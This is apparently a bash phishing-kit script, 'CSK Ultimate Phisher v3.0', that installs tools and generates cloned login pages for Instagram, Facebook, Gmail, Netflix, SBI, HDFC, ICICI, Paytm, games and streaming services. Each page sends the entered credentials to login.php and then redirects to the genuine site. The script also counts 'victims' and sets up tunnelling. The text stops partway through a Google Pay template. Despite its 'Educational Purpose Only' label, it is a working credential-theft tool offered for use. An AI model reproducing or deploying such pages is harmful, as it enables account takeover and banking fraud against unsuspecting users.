#!/bin/bash
# ==============================================
# CSK ULTIMATE PHISHER v3.0 - COMPLETE EDITION
# Educational Purpose Only
# Created for cybersecurity awareness & testing
# ==============================================

# Color Codes
G='\033[92m'
Y='\033[93m'
R='\033[91m'
C='\033[96m'
B='\033[94m'
P='\033[95m'
W='\033[97m'
N='\033[0m'
BOLD='\033[1m'
BLINK='\033[5m'

# Global Variables
VERSION="3.0"
AUTHOR="CSK"
PLATFORM=""
WINDOWS_MODE=false
TERMUX_MODE=false
SESSION_FILE=".csk_session"
BOT_TOKEN=""
CHAT_ID=""
AUTO_CLEANUP=true
PORT=3333
PHP_PID=""
NGROK_PID=""
CF_PID=""
SSH_PID=""
LOCALX_PID=""
PAGEKITE_PID=""
ENCRYPTION_KEY="csk_secure_key_2024"
VICTIM_COUNT=0
TOTAL_VISITS=0
START_TIME=$(date +%s)
LANGUAGE="en"

# ==============================================
# LANGUAGE SUPPORT
# ==============================================
load_language() {
    case $LANGUAGE in
        "en")
            TXT_WELCOME="Welcome"
            TXT_SELECT="Select option"
            TXT_VICTIMS="Victims"
            TXT_TUNNEL="Tunnel"
            TXT_EXIT="Exit"
            ;;
        "hi")
            TXT_WELCOME="स्वागत है"
            TXT_SELECT="विकल्प चुनें"
            TXT_VICTIMS="पीड़ित"
            TXT_TUNNEL="सुरंग"
            TXT_EXIT="बाहर जाएं"
            ;;
        "ur")
            TXT_WELCOME="خوش آمدید"
            TXT_SELECT="آپشن منتخب کریں"
            TXT_VICTIMS="متاثرین"
            TXT_TUNNEL="سرنگ"
            TXT_EXIT="باہر جائیں"
            ;;
    esac
}

# ==============================================
# PLATFORM DETECTION
# ==============================================
detect_platform() {
    echo -e "${C}[*] ${TXT_WELCOME} to CSK PHISHER v3.0${N}"
    echo -e "${C}[*] Detecting platform...${N}"
    
    # Termux detection
    if [[ -d "/data/data/com.termux" ]] || [[ -n "$PREFIX" ]]; then
        TERMUX_MODE=true
        PLATFORM="Termux (Android)"
        PORT=8080
        echo -e "${G}[+] Termux detected - Optimized mode enabled${N}"
    
    # Windows detection
    elif [[ "$(uname -a)" == *"MINGW"* ]] || [[ "$(uname -a)" == *"MSYS"* ]] || [[ "$(uname -a)" == *"CYGWIN"* ]]; then
        WINDOWS_MODE=true
        PLATFORM="Windows"
        echo -e "${G}[+] Windows detected${N}"
        function killall() { taskkill /F /IM "$1" 2>/dev/null; }
    
    # Linux/macOS
    else
        PLATFORM=$(uname -s)
        echo -e "${G}[+] $PLATFORM detected${N}"
    fi
    sleep 1
}

# ==============================================
# BANNER
# ==============================================
banner() {
    clear
    echo -e "${P}"
    echo "    ██████╗███████╗██╗  ██╗"
    echo "   ██╔════╝██╔════╝██║ ██╔╝"
    echo "   ██║     ███████╗█████╔╝ "
    echo "   ██║     ╚════██║██╔═██╗ "
    echo "   ╚██████╗███████║██║  ██╗"
    echo "    ╚═════╝╚══════╝╚═╝  ╚═╝"
    echo -e "${N}"
    echo -e "${Y}╔══════════════════════════════════════════════╗${N}"
    echo -e "${Y}║   ${BLINK}⚡ CSK PHISHER v3.0 COMPLETE ⚡${N}${Y}        ║${N}"
    echo -e "${Y}║     Created by: CRYPTIX SHADOW KERNEL       ║${N}"
    echo -e "${Y}║         Educational Purpose Only            ║${N}"
    echo -e "${Y}╚══════════════════════════════════════════════╝${N}"
    echo ""
    echo -e "${C}[*] Platform: $PLATFORM${N}"
    echo -e "${C}[*] Version: $VERSION${N}"
    echo -e "${C}[*] Date: $(date)${N}"
    echo ""
}

# ==============================================
# INSTALL DEPENDENCIES
# ==============================================
install_deps() {
    echo -e "${C}[*] Installing dependencies...${N}"
    
    if [[ "$TERMUX_MODE" == true ]]; then
        pkg update -y > /dev/null 2>&1
        pkg install -y php wget unzip git openssh termux-api ncurses-utils ruby curl > /dev/null 2>&1
        gem install lolcat > /dev/null 2>&1
    else
        if ! command -v php &> /dev/null; then
            if [[ "$PLATFORM" == "Darwin" ]]; then
                brew install php > /dev/null 2>&1
            else
                sudo apt-get update > /dev/null 2>&1
                sudo apt-get install -y php php-curl php-zip wget unzip git curl qrencode tor > /dev/null 2>&1
            fi
        fi
    fi
    echo -e "${G}[+] Dependencies installed${N}"
    sleep 1
}

# ==============================================
# CREATE 25 TEMPLATES
# ==============================================
create_templates() {
    echo -e "${C}[*] Creating 25 premium templates...${N}"
    mkdir -p templates
    
    # Template 1: Instagram
    cat > templates/instagram.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif; }
        body { background: #fafafa; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 350px; width: 100%; padding: 20px; }
        .logo { text-align: center; margin: 20px 0; font-size: 40px; font-weight: 600; background: linear-gradient(45deg, #f09433, #d62976, #962fbf, #4f5bd5); -webkit-background-clip: text; -webkit-text-fill-color: transparent; }
        .card { background: white; border: 1px solid #dbdbdb; border-radius: 8px; padding: 40px 40px 20px; }
        input { width: 100%; padding: 12px; margin: 8px 0; background: #fafafa; border: 1px solid #dbdbdb; border-radius: 6px; }
        button { width: 100%; background: #0095f6; color: white; border: none; padding: 10px; border-radius: 8px; font-weight: 600; margin: 15px 0; cursor: pointer; }
        .footer { text-align: center; margin-top: 20px; }
        input:focus { outline: none; border-color: #b2b2b2; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">Instagram</div>
        <div class="card">
            <input type="text" id="username" placeholder="Phone number, username or email">
            <input type="password" id="password" placeholder="Password">
            <button onclick="login()">Log in</button>
            <div style="text-align: center; color: #385185; margin: 15px 0;">Log in with Facebook</div>
        </div>
        <div class="footer">Don't have an account? Sign up</div>
    </div>
    <script>
        function login() {
            var u = document.getElementById('username').value;
            var p = document.getElementById('password').value;
            fetch('login.php?u='+encodeURIComponent(u)+'&p='+encodeURIComponent(p));
            window.location.href = 'https://www.instagram.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 2: Facebook
    cat > templates/facebook.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Facebook</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: Helvetica, Arial, sans-serif; }
        body { background: #f0f2f5; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; padding: 20px; }
        .logo { color: #1877f2; font-size: 50px; font-weight: 700; text-align: center; margin-bottom: 20px; }
        .card { background: white; border-radius: 8px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); padding: 20px; }
        input { width: 100%; padding: 14px; margin: 8px 0; border: 1px solid #dddfe2; border-radius: 6px; font-size: 17px; }
        button { width: 100%; background: #1877f2; color: white; border: none; padding: 12px; border-radius: 6px; font-size: 20px; font-weight: 600; margin: 10px 0; cursor: pointer; }
        .forgot { text-align: center; margin: 15px 0; }
        .forgot a { color: #1877f2; text-decoration: none; font-size: 14px; }
        .divider { border-bottom: 1px solid #dadde1; margin: 20px 0; }
        .create-btn { background: #42b72a; font-size: 17px; }
        input:focus { outline: none; border-color: #1877f2; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">facebook</div>
        <div class="card">
            <input type="text" id="email" placeholder="Email or phone number">
            <input type="password" id="pass" placeholder="Password">
            <button onclick="login()">Log in</button>
            <div class="forgot"><a href="#">Forgotten password?</a></div>
            <div class="divider"></div>
            <button class="create-btn" onclick="create()">Create new account</button>
        </div>
    </div>
    <script>
        function login() {
            var e = document.getElementById('email').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?email='+encodeURIComponent(e)+'&pass='+encodeURIComponent(p));
            window.location.href = 'https://www.facebook.com/';
        }
        function create() {
            window.location.href = 'https://www.facebook.com/r.php';
        }
    </script>
</body>
</html>
EOF

    # Template 3: WhatsApp
    cat > templates/whatsapp.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>WhatsApp Web</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Segoe UI', Helvetica, Arial, sans-serif; }
        body { background: #111b21; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 1000px; width: 100%; height: 90vh; background: #222e35; border-radius: 10px; display: flex; }
        .sidebar { width: 30%; background: #111b21; border-right: 1px solid #2a3942; }
        .main { width: 70%; display: flex; flex-direction: column; }
        .header { padding: 10px; background: #202c33; color: #fff; }
        .chat { flex: 1; background: #0b141a; display: flex; justify-content: center; align-items: center; }
        .qr-box { background: white; padding: 20px; border-radius: 20px; text-align: center; }
        .qr-text { color: #8696a0; margin-top: 10px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="sidebar"></div>
        <div class="main">
            <div class="header">WhatsApp Web</div>
            <div class="chat">
                <div class="qr-box">
                    <div style="width: 200px; height: 200px; background: #000; margin: 0 auto;"></div>
                    <div class="qr-text">Scan QR code with WhatsApp</div>
                </div>
            </div>
        </div>
    </div>
</body>
</html>
EOF

    # Template 4: Gmail
    cat > templates/gmail.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Gmail</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Google Sans', Roboto, Arial, sans-serif; }
        body { background: #fff; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 450px; width: 100%; padding: 48px 40px; }
        .logo { text-align: center; margin-bottom: 20px; }
        .logo img { width: 75px; }
        h1 { font-size: 24px; font-weight: 400; text-align: center; margin-bottom: 30px; }
        input { width: 100%; padding: 13px 15px; border: 1px solid #dadce0; border-radius: 4px; font-size: 16px; margin: 8px 0; }
        button { background: #1a73e8; color: white; border: none; padding: 9px 24px; border-radius: 4px; font-size: 14px; font-weight: 500; cursor: pointer; float: right; }
        input:focus { outline: none; border-color: #1a73e8; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">
            <span style="font-size: 48px; color: #1a73e8;">G</span>
            <span style="font-size: 48px; color: #d93025;">o</span>
            <span style="font-size: 48px; color: #f4b400;">o</span>
            <span style="font-size: 48px; color: #1a73e8;">g</span>
            <span style="font-size: 48px; color: #0f9d58;">l</span>
            <span style="font-size: 48px; color: #d93025;">e</span>
        </div>
        <h1>Sign in to continue to Gmail</h1>
        <input type="email" id="email" placeholder="Email or phone">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Next</button>
    </div>
    <script>
        function login() {
            var e = document.getElementById('email').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?email='+e+'&pass='+p);
            window.location.href = 'https://mail.google.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 5: Netflix
    cat > templates/netflix.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Netflix</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Helvetica Neue', Helvetica, Arial, sans-serif; }
        body { background: #000; min-height: 100vh; display: flex; justify-content: center; align-items: center; }
        .container { max-width: 450px; width: 100%; background: rgba(0,0,0,0.75); border-radius: 4px; padding: 60px 68px; }
        h1 { color: #fff; font-size: 32px; font-weight: 500; margin-bottom: 28px; }
        input { width: 100%; padding: 16px 20px; background: #333; border: none; border-radius: 4px; color: #fff; font-size: 16px; margin-bottom: 16px; }
        button { width: 100%; padding: 16px; background: #e50914; color: #fff; font-size: 16px; font-weight: 700; border: none; border-radius: 4px; cursor: pointer; }
        .help { color: #b3b3b3; font-size: 13px; margin-top: 16px; }
    </style>
</head>
<body>
    <div class="container">
        <h1>Sign In</h1>
        <input type="text" id="email" placeholder="Email or phone number">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Sign In</button>
        <div class="help">New to Netflix? Sign up now.</div>
    </div>
    <script>
        function login() {
            var e = document.getElementById('email').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?email='+e+'&pass='+p);
            window.location.href = 'https://www.netflix.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 6: Telegram
    cat > templates/telegram.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Telegram</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif; }
        body { background: #0e1621; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; background: #17212b; border-radius: 10px; padding: 30px; }
        h2 { color: #fff; text-align: center; margin-bottom: 20px; }
        input { width: 100%; padding: 15px; background: #242f3d; border: 1px solid #3e4a5a; border-radius: 8px; color: #fff; margin: 8px 0; }
        button { width: 100%; padding: 15px; background: #2b5278; color: #fff; border: none; border-radius: 8px; font-size: 16px; font-weight: 600; cursor: pointer; }
        .phone-input { display: flex; gap: 10px; }
        .country-code { width: 30%; }
        .phone-number { width: 70%; }
    </style>
</head>
<body>
    <div class="container">
        <h2>Sign in to Telegram</h2>
        <div class="phone-input">
            <input type="text" class="country-code" id="code" value="+91" placeholder="Code">
            <input type="text" class="phone-number" id="phone" placeholder="Phone number">
        </div>
        <button onclick="login()">Next</button>
    </div>
    <script>
        function login() {
            var c = document.getElementById('code').value;
            var p = document.getElementById('phone').value;
            fetch('login.php?phone='+c+p);
            window.location.href = 'https://telegram.org/';
        }
    </script>
</body>
</html>
EOF

    # Template 7: Snapchat
    cat > templates/snapchat.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Snapchat</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif; }
        body { background: #fffc00; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; background: white; border-radius: 20px; padding: 40px; text-align: center; }
        .logo { font-size: 40px; font-weight: 700; margin-bottom: 30px; }
        input { width: 100%; padding: 15px; margin: 8px 0; border: 1px solid #ddd; border-radius: 10px; }
        button { width: 100%; padding: 15px; background: #fffc00; border: none; border-radius: 10px; font-size: 16px; font-weight: 600; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">Snapchat</div>
        <input type="text" id="username" placeholder="Username">
        <input type="password" id="password" placeholder="Password">
        <button onclick="login()">Log In</button>
    </div>
    <script>
        function login() {
            var u = document.getElementById('username').value;
            var p = document.getElementById('password').value;
            fetch('login.php?u='+u+'&p='+p);
            window.location.href = 'https://www.snapchat.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 8: Twitter
    cat > templates/twitter.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>X / Twitter</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Helvetica, Arial, sans-serif; }
        body { background: #000; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; padding: 40px; text-align: center; }
        .logo { font-size: 40px; color: #fff; margin-bottom: 30px; }
        input { width: 100%; padding: 15px; margin: 8px 0; background: #202327; border: 1px solid #2f3336; border-radius: 4px; color: #fff; }
        button { width: 100%; padding: 15px; background: #1d9bf0; color: #fff; border: none; border-radius: 30px; font-size: 16px; font-weight: 600; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">X</div>
        <input type="text" id="email" placeholder="Phone, email, or username">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Log in</button>
    </div>
    <script>
        function login() {
            var e = document.getElementById('email').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?email='+e+'&pass='+p);
            window.location.href = 'https://twitter.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 9: Amazon
    cat > templates/amazon.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amazon Sign In</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Amazon Ember', Arial, sans-serif; }
        body { background: #fff; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 350px; width: 100%; border: 1px solid #ddd; border-radius: 8px; padding: 20px; }
        .logo { font-size: 28px; font-weight: 400; margin-bottom: 20px; }
        h2 { font-size: 28px; font-weight: 400; margin-bottom: 20px; }
        input { width: 100%; padding: 8px; border: 1px solid #a6a6a6; border-radius: 3px; margin: 8px 0; }
        button { width: 100%; background: #f0c14b; border: 1px solid #a88734; padding: 8px; border-radius: 3px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">amazon</div>
        <h2>Sign-In</h2>
        <input type="email" id="email" placeholder="Email">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Sign-In</button>
    </div>
    <script>
        function login() {
            var e = document.getElementById('email').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?email='+e+'&pass='+p);
            window.location.href = 'https://www.amazon.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 10: SBI
    cat > templates/sbi.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>SBI Online Banking</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: Arial, sans-serif; }
        body { background: #2c3e50; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; background: white; border-radius: 5px; padding: 30px; }
        .logo { color: #1a5276; font-size: 24px; font-weight: bold; text-align: center; margin-bottom: 30px; }
        input { width: 100%; padding: 12px; margin: 8px 0; border: 1px solid #ddd; border-radius: 4px; }
        button { width: 100%; padding: 12px; background: #1a5276; color: white; border: none; border-radius: 4px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">State Bank of India</div>
        <input type="text" id="user" placeholder="Username">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Login</button>
    </div>
    <script>
        function login() {
            var u = document.getElementById('user').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?u='+u+'&p='+p);
            window.location.href = 'https://www.onlinesbi.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 11: Free Fire
    cat > templates/freefire.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Free Fire - Login</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: Arial, sans-serif; }
        body { background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; background: white; border-radius: 10px; padding: 30px; text-align: center; }
        .logo { font-size: 30px; font-weight: bold; color: #764ba2; margin-bottom: 30px; }
        input { width: 100%; padding: 12px; margin: 8px 0; border: 1px solid #ddd; border-radius: 5px; }
        button { width: 100%; padding: 12px; background: #667eea; color: white; border: none; border-radius: 5px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">FREE FIRE</div>
        <input type="text" id="id" placeholder="Player ID">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Login</button>
    </div>
    <script>
        function login() {
            var i = document.getElementById('id').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?id='+i+'&pass='+p);
            window.location.href = 'https://ff.garena.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 12: PUBG
    cat > templates/pubg.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PUBG Mobile</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: Arial, sans-serif; }
        body { background: #1e1e2f; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; background: #2d2d44; border-radius: 10px; padding: 30px; color: white; }
        .logo { text-align: center; font-size: 28px; font-weight: bold; color: #ffbb00; margin-bottom: 30px; }
        input { width: 100%; padding: 12px; margin: 8px 0; background: #1e1e2f; border: 1px solid #ffbb00; color: white; border-radius: 5px; }
        button { width: 100%; padding: 12px; background: #ffbb00; color: #1e1e2f; border: none; border-radius: 5px; cursor: pointer; font-weight: bold; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">PUBG MOBILE</div>
        <input type="text" id="id" placeholder="Player ID">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Login</button>
    </div>
    <script>
        function login() {
            var i = document.getElementById('id').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?id='+i+'&pass='+p);
            window.location.href = 'https://www.pubgmobile.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 13: Prime Video
    cat > templates/primevideo.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Prime Video</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Amazon Ember', Arial, sans-serif; }
        body { background: #0f171e; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; background: #1a242b; border-radius: 8px; padding: 40px; }
        .logo { color: #00a8e1; font-size: 32px; font-weight: bold; text-align: center; margin-bottom: 30px; }
        input { width: 100%; padding: 12px; margin: 10px 0; background: #0f171e; border: 1px solid #3b4a5a; color: white; border-radius: 4px; }
        button { width: 100%; padding: 12px; background: #00a8e1; color: white; border: none; border-radius: 4px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">prime video</div>
        <input type="email" id="email" placeholder="Email">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Sign In</button>
    </div>
    <script>
        function login() {
            var e = document.getElementById('email').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?email='+e+'&pass='+p);
            window.location.href = 'https://www.primevideo.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 14: Hotstar
    cat > templates/hotstar.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Disney+ Hotstar</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Poppins', sans-serif; }
        body { background: #0b0b15; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; background: #1a1a2e; border-radius: 10px; padding: 40px; }
        .logo { color: #00a8e1; font-size: 24px; font-weight: bold; text-align: center; margin-bottom: 30px; }
        input { width: 100%; padding: 12px; margin: 10px 0; background: #16213e; border: none; color: white; border-radius: 5px; }
        button { width: 100%; padding: 12px; background: #00a8e1; color: white; border: none; border-radius: 5px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">Disney+ Hotstar</div>
        <input type="email" id="email" placeholder="Email">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Sign In</button>
    </div>
    <script>
        function login() {
            var e = document.getElementById('email').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?email='+e+'&pass='+p);
            window.location.href = 'https://www.hotstar.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 15: ZEE5
    cat > templates/zee5.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>ZEE5</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: Arial, sans-serif; }
        body { background: #0b0b15; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; background: #14141f; border-radius: 10px; padding: 40px; }
        .logo { color: #ff5722; font-size: 28px; font-weight: bold; text-align: center; margin-bottom: 30px; }
        input { width: 100%; padding: 12px; margin: 10px 0; background: #1e1e2e; border: none; color: white; border-radius: 5px; }
        button { width: 100%; padding: 12px; background: #ff5722; color: white; border: none; border-radius: 5px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">ZEE5</div>
        <input type="email" id="email" placeholder="Email">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Sign In</button>
    </div>
    <script>
        function login() {
            var e = document.getElementById('email').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?email='+e+'&pass='+p);
            window.location.href = 'https://www.zee5.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 16: Minecraft
    cat > templates/minecraft.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Minecraft</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Minecraft', Arial, sans-serif; }
        body { background: #1a1a1a; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; background: #2d2d2d; border: 4px solid #4caf50; border-radius: 10px; padding: 40px; }
        .logo { color: #4caf50; font-size: 32px; font-weight: bold; text-align: center; margin-bottom: 30px; }
        input { width: 100%; padding: 12px; margin: 10px 0; background: #1a1a1a; border: 2px solid #4caf50; color: white; border-radius: 5px; }
        button { width: 100%; padding: 12px; background: #4caf50; color: white; border: none; border-radius: 5px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">MINECRAFT</div>
        <input type="text" id="user" placeholder="Username">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Login</button>
    </div>
    <script>
        function login() {
            var u = document.getElementById('user').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?u='+u+'&p='+p);
            window.location.href = 'https://www.minecraft.net/';
        }
    </script>
</body>
</html>
EOF

    # Template 17: HDFC
    cat > templates/hdfc.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>HDFC Bank NetBanking</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: Arial, sans-serif; }
        body { background: #004b8d; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; background: white; border-radius: 10px; padding: 30px; }
        .logo { color: #004b8d; font-size: 24px; font-weight: bold; text-align: center; margin-bottom: 30px; }
        input { width: 100%; padding: 12px; margin: 8px 0; border: 1px solid #ddd; border-radius: 4px; }
        button { width: 100%; padding: 12px; background: #004b8d; color: white; border: none; border-radius: 4px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">HDFC Bank</div>
        <input type="text" id="user" placeholder="Customer ID">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Login</button>
    </div>
    <script>
        function login() {
            var u = document.getElementById('user').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?u='+u+'&p='+p);
            window.location.href = 'https://netbanking.hdfcbank.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 18: ICICI
    cat > templates/icici.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>ICICI Bank iMobile</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: Arial, sans-serif; }
        body { background: #f5821f; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; background: white; border-radius: 10px; padding: 30px; }
        .logo { color: #f5821f; font-size: 24px; font-weight: bold; text-align: center; margin-bottom: 30px; }
        input { width: 100%; padding: 12px; margin: 8px 0; border: 1px solid #ddd; border-radius: 4px; }
        button { width: 100%; padding: 12px; background: #f5821f; color: white; border: none; border-radius: 4px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">ICICI Bank</div>
        <input type="text" id="user" placeholder="User ID">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Login</button>
    </div>
    <script>
        function login() {
            var u = document.getElementById('user').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?u='+u+'&p='+p);
            window.location.href = 'https://www.icicibank.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 19: Paytm
    cat > templates/paytm.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Paytm</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: Arial, sans-serif; }
        body { background: #00baf2; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; background: white; border-radius: 10px; padding: 30px; }
        .logo { color: #00baf2; font-size: 28px; font-weight: bold; text-align: center; margin-bottom: 30px; }
        input { width: 100%; padding: 12px; margin: 8px 0; border: 1px solid #ddd; border-radius: 4px; }
        button { width: 100%; padding: 12px; background: #00baf2; color: white; border: none; border-radius: 4px; cursor: pointer; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">Paytm</div>
        <input type="text" id="mobile" placeholder="Mobile Number">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="login()">Login</button>
    </div>
    <script>
        function login() {
            var m = document.getElementById('mobile').value;
            var p = document.getElementById('pass').value;
            fetch('login.php?mobile='+m+'&pass='+p);
            window.location.href = 'https://paytm.com/';
        }
    </script>
</body>
</html>
EOF

    # Template 20: Google Pay
    cat > templates/gpay.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Google Pay</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Google Sans', sans-serif; }
        body { background: #f8f9fa; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { max-width: 400px; width: 100%; background: white; border-radius: 10px; padding: 30px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
